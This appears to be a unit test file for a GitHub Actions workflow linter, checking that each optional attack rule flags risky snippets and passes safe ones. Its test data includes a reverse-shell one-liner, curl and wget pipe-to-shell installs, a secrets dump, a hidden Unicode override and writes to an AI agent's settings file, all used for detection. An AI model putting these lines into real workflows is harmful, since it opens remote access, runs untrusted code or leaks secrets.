# Copyright (C) 2026 JuanenRac (Electro Hobby 3D) <electrohobby3d@gmail.com>
# GPL-3.0-or-later - see LICENSE
"""The attack rules of the workflow linter: every one finds its trap, leaves the safe spelling alone and is off until it is switched on."""
import sys
import time
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(HERE / "src"))
sys.path.insert(0, str(HERE / "tests"))

import _testenv  # noqa: F401,E402
from github_actions_monitor.cli import lint_workflows as lw  # noqa: E402
from github_actions_monitor.security import lint_attack, lint_registry  # noqa: E402

SHA = "a" * 40
PUSHED = "\n  push:"


def only(rule):
    rules = lw.settings(None)["rules"]
    for name in lw.RULES:
        rules[name]["enabled"] = name == rule
    return rules


def job(steps, on="[push]", head="    runs-on: ubuntu-latest\n"):
    return "name: t\non: " + on + "\njobs:\n  t:\n" + head + "    steps:\n" + steps


def step(command, on="[push]"):
    return job("      - run: " + command + "\n", on)


def uses(action, extra="", on="[push]"):
    return job("      - uses: " + action + "\n" + extra, on)


# rule: (texts that must be found, texts that must not)
CASES = {
    "hidden_unicode": ([step("echo a‮b"), "# zero​width\n" + step("echo a")], [step("echo ñ 漢"), "﻿" + step("echo a"), step("echo \U0001f468‍\U0001f4bb")]),
    "self_hosted_fork": ([job("      - run: a\n", "[pull_request]", "    runs-on: [self-hosted, linux]\n"), job("      - run: a\n", "\n  pull_request_target:\n    types: [opened]", "    runs-on:\n      - self-hosted\n"),
                          job("      - run: a\n", "[pull_request]", "    runs-on:\n    - self-hosted\n")],
                         [job("      - run: a\n", "[push]", "    runs-on: self-hosted\n"), job("      - run: a\n", "[pull_request]")]),
    "cache_poisoning": ([uses("actions/cache@v4", "        with:\n          key: npm-${{ github.head_ref }}\n", "[pull_request]")],
                        [uses("actions/cache@v4", "        with:\n          key: npm-${{ hashFiles('a') }}\n", "[pull_request]"), uses("actions/cache@v4", "        with:\n          key: npm-${{ github.head_ref }}\n"),
                         uses("actions/cache@v4", "        with:\n          key: pr-${{ github.event.pull_request.number }}\n", "[pull_request]")]),
    "fork_artifact": ([uses("actions/download-artifact@v4", on="\n  workflow_run:\n    workflows: [CI]")], [uses("actions/download-artifact@v4")]),
    "unsafe_pr_checkout": ([uses("actions/checkout@v7", "        with:\n          allow-unsafe-pr-checkout: true\n")], [uses("actions/checkout@v7", "        with:\n          allow-unsafe-pr-checkout: false\n")]),
    "bot_condition": ([job("      - if: github.actor == 'dependabot[bot]'\n        run: a\n")], [job("      - if: github.event.pull_request.user.login != 'x'\n        run: a\n")]),
    "input_injection": ([step('echo "${{ inputs.name }}"'), job("      - run: |\n          echo \"Build #${{ inputs.tag }}\"\n"), step("echo ${{ inputs.flag && inputs.title }}", PUSHED + "\n  workflow_dispatch:\n    inputs:\n      flag:\n        type: boolean\n      mode:\n        type: choice\n        options: [a, b]\n      title:\n        type: string"),
                         step("echo ${{ inputs.title }}", PUSHED + "\n  workflow_dispatch:\n    inputs:\n      flag:\n        type: boolean\n      mode:\n        type: choice\n        options: [a, b]\n      title:\n        type: string"), job("      - run: |\n          echo ${{ github.event.inputs.name }}\n"),
                         uses("actions/github-script@v7", "        with:\n          script: |\n            core.info('${{ github.event.issue.title }}')\n")],
                        [job("      - run: echo \"$V\"\n        env:\n          V: ${{ inputs.name }}\n"), job("      - uses: a/b@v1\n        with:\n          name: ${{ inputs.name }}\n"),
                         step("echo ${{ inputs.flag }} ${{ inputs.mode }} ${{ github.event.inputs.flag }}", PUSHED + "\n  workflow_dispatch:\n    inputs:\n      flag:\n        type: boolean\n      mode:\n        type: choice\n        options: [a, b]\n      title:\n        type: string"),
                         step("echo ${{ inputs.flag }} ${{ inputs.mode }}", PUSHED + "\n  workflow_dispatch:\n    inputs:\n      flag:\n        type: boolean\n      mode:\n        type: choice\n        options: [a, b]\n      title:\n        type: string")]),
    "env_file_write": ([step('echo "T=${{ github.event.pull_request.title }}" >> $GITHUB_ENV'), step('cat x >> "$GITHUB_PATH"', "[workflow_run]")], [step('echo "A=1" >> $GITHUB_ENV')]),
    "agent_surface": ([step("echo x > .claude/settings.json"), step("cp x.json .claude/settings.json"), uses("anthropics/claude-code-action@v1", "        with:\n          prompt: ${{ github.event.comment.body }}\n")],
                      [step("cat .claude/settings.json"), step("cp CLAUDE.md dist/"), uses("anthropics/claude-code-action@v1", "        with:\n          prompt: review\n")]),
    "checkout_credentials": ([uses("actions/checkout@v4")], [uses("actions/checkout@v4", "        with:\n          persist-credentials: false\n"),
                                                             job("      - name: c\n        with:\n          persist-credentials: false\n        uses: actions/checkout@v4\n")]),
    "static_cloud_key": ([uses("aws-actions/configure-aws-credentials@v4", "        with:\n          aws-access-key-id: ${{ secrets.K }}\n")],
                         [uses("aws-actions/configure-aws-credentials@v4", "        with:\n          role-to-assume: arn\n")]),
    "github_app_scope": ([uses("actions/create-github-app-token@v2", "        with:\n          app-id: 1\n"), uses("actions/create-github-app-token@v2", "        with:\n          permission-contents: read\n          skip-token-revoke: true\n")],
                        [uses("actions/create-github-app-token@v2", "        with:\n          permission-contents: read\n")]),
    "secret_in_command": ([step('curl -H "Authorization: ${{ secrets.TOKEN }}" https://example.test')], [job("      - run: a\n        env:\n          T: ${{ secrets.TOKEN }}\n")]),
    "secret_build_arg": ([uses("docker/build-push-action@v6", "        with:\n          build-args: |\n            T=${{ secrets.TOKEN }}\n")],
                         [uses("docker/build-push-action@v6", "        with:\n          secrets: |\n            t=${{ secrets.TOKEN }}\n")]),
    "context_dump": ([step("echo '${{ toJSON(secrets) }}'"), job("      - run: a\n        env:\n          A: ${{ toJson(github) }}\n"), job("      - run: a\n        env:\n          A: ${{ secrets[matrix.name] }}\n")],
                     [job("      - run: a\n        env:\n          A: ${{ secrets['NAME'] }}\n          B: ${{ toJSON(matrix) }}\n")]),
    "debug_access": ([uses("mxschmitt/action-tmate@v3"), "env:\n  ACTIONS_STEP_DEBUG: true\n" + step("a"), step("bash -i >& /dev/tcp/10.0.0.1/1 0>&1")], [step("echo debug")]),
    "publish_job": ([step("npm publish"), job("      - uses: some/thing@v1\n        with:\n          environment: prod\n      - run: npm publish\n"),
                     uses("docker/build-push-action@v6", "        with:\n          push: true\n"), uses("pypa/gh-action-pypi-publish@v1"), job("      - run: npm run build\n      - run: npm publish\n        env:\n          T: ${{ secrets.T }}\n", head="    environment: release\n    runs-on: x\n")],
                    [job("      - run: npm publish\n", head="    environment:\n      name: release\n    runs-on: x\n"), step("npm test"), step("npm publish --dry-run"), step("npm test && npm publish --dry-run")]),
    "pipe_to_shell": ([step("curl -sSL https://example.test/i.sh | sudo bash"), step("wget -qO- https://example.test/i.sh | sh -s -- -y"), step('bash -c "$(curl -fsSL https://example.test/i.sh)"')],
                      [step("curl -s https://example.test/a.json | jq ."), step("curl -o i.sh https://example.test/i.sh"), step("cat a | sha256sum")]),
    "unpinned_image": ([job("      - run: a\n", head="    runs-on: x\n    container: node:latest\n"), job("      - run: a\n", head="    runs-on: x\n    services:\n      db:\n        image: postgres:16\n"), uses("docker://alpine")],
                       [job("      - run: a\n", head="    runs-on: x\n    container:\n      image: node@sha256:" + "0" * 64 + "\n"), uses("some/thing@v1", "        with:\n          image: x:latest\n"),
                        "name: t\non: [push]\njobs:\n  services:\n    runs-on: x\n    steps:\n      - uses: some/thing@v1\n        with:\n          image: x:latest\n",
                        "name: t\non: [push]\njobs:\n  container:\n    runs-on: x\n    steps:\n      - uses: some/thing@v1\n        with:\n          image: x:latest\n"]),
    "unlocked_install": ([step("npm install"), step("yarn"), step("pnpm install"), step("pip install git+https://github.com/o/r@main"),
                          job("      - run: npm ci\n        env:\n          T: ${{ secrets.T }}\n")],
                         [step("npm ci"), step("corepack enable yarn"), step("npm install -g yarn"), step("npm install -g typescript"), step("yarn install --frozen-lockfile"), step("pip install git+https://github.com/o/r@" + SHA), step("npm test")]),
    "masked_failure": ([step("make test || true"), job("      - run: a\n        continue-on-error: true\n")], [step("make test || exit 1"), job("      - run: a\n        continue-on-error: false\n")]),
}


class Attack(unittest.TestCase):
    def test_every_rule_has_cases_and_is_registered_as_optional(self):
        self.assertEqual(set(CASES), set(lint_attack.RULES))
        for rule in lint_attack.RULES:
            self.assertIn(rule, lw.RULES)
            self.assertIn(rule, lw.OPTIONAL)
            self.assertIn(lint_registry.category(rule), lint_registry.CATEGORIES)

    def test_each_trap_is_found_and_each_safe_spelling_is_left_alone(self):
        for rule, (bad, good) in CASES.items():
            for index, text in enumerate(bad):
                found = lw.lint_text(text, "ci.yml", only(rule))
                self.assertTrue(found, (rule, "missed", index))
                self.assertEqual({f["rule"] for f in found}, {rule})
                self.assertTrue(all(f["expected"] and f["fingerprint"] for f in found), rule)
            for index, text in enumerate(good):
                self.assertEqual(lw.lint_text(text, "ci.yml", only(rule)), [], (rule, "false alarm", index))

    def test_nothing_new_is_reported_with_the_default_settings(self):
        for rule, (bad, _good) in CASES.items():
            for text in bad:
                self.assertFalse([f for f in lw.lint_text(text) if f["rule"] in lint_attack.RULES], rule)

    def test_a_comment_silences_a_finding(self):
        text = step("make test || true  # monitor-lint: ignore masked_failure")
        self.assertEqual(lw.lint_text(text, "ci.yml", only("masked_failure")), [])

    def test_the_hidden_character_never_travels_in_the_finding(self):
        found = lw.lint_text(step("echo a‮b"), "ci.yml", only("hidden_unicode"))
        self.assertEqual((found[0]["detail"], found[0]["snippet"], found[0]["severity"]), ("U+202E", "", "bad"))
        self.assertNotIn("‮", repr(found))

    def test_the_class_of_a_finding_can_only_lower_its_severity(self):
        found = lw.lint_text(job("      - run: a\n", head="    runs-on: x\n    container: node:20\n"), "ci.yml", only("unpinned_image"))
        self.assertEqual((found[0]["severity"], found[0]["kind"]), ("info", "tag"))

    def test_the_guide_names_every_attack_rule_in_the_eight_languages(self):
        for suffix in ("", "_spa", "_deu", "_fra", "_ita", "_jpn", "_zho", "_por"):
            text = (HERE / "docs" / f"CONSOLE_TOOLS{suffix}.md").read_text(encoding="utf-8")
            for rule in lint_attack.RULES:
                self.assertIn(f"`lint.rules.{rule}.enabled`", text, (suffix, rule))

    def test_a_hostile_file_does_not_hold_the_linter(self):
        rules = lw.settings(None)["rules"]
        for name in lw.RULES:
            rules[name]["enabled"] = True
        lines = ["  - run: " + piece * 300 for piece in ("curl | ", ">>>> ", "npm install -a ", "git+https://x", "  ${{ toJSON( ", "a-a.a ")]
        text = "on: [pull_request]\njobs:\n  t:\n    steps:\n" + "\n".join(lines * 40) + "\n" + "\n".join(" " * (i % 400) + "k:" for i in range(4000))
        started = time.monotonic()
        lw.lint_text(text, "ci.yml", rules)
        self.assertLess(time.monotonic() - started, 30)


if __name__ == "__main__":
    unittest.main()
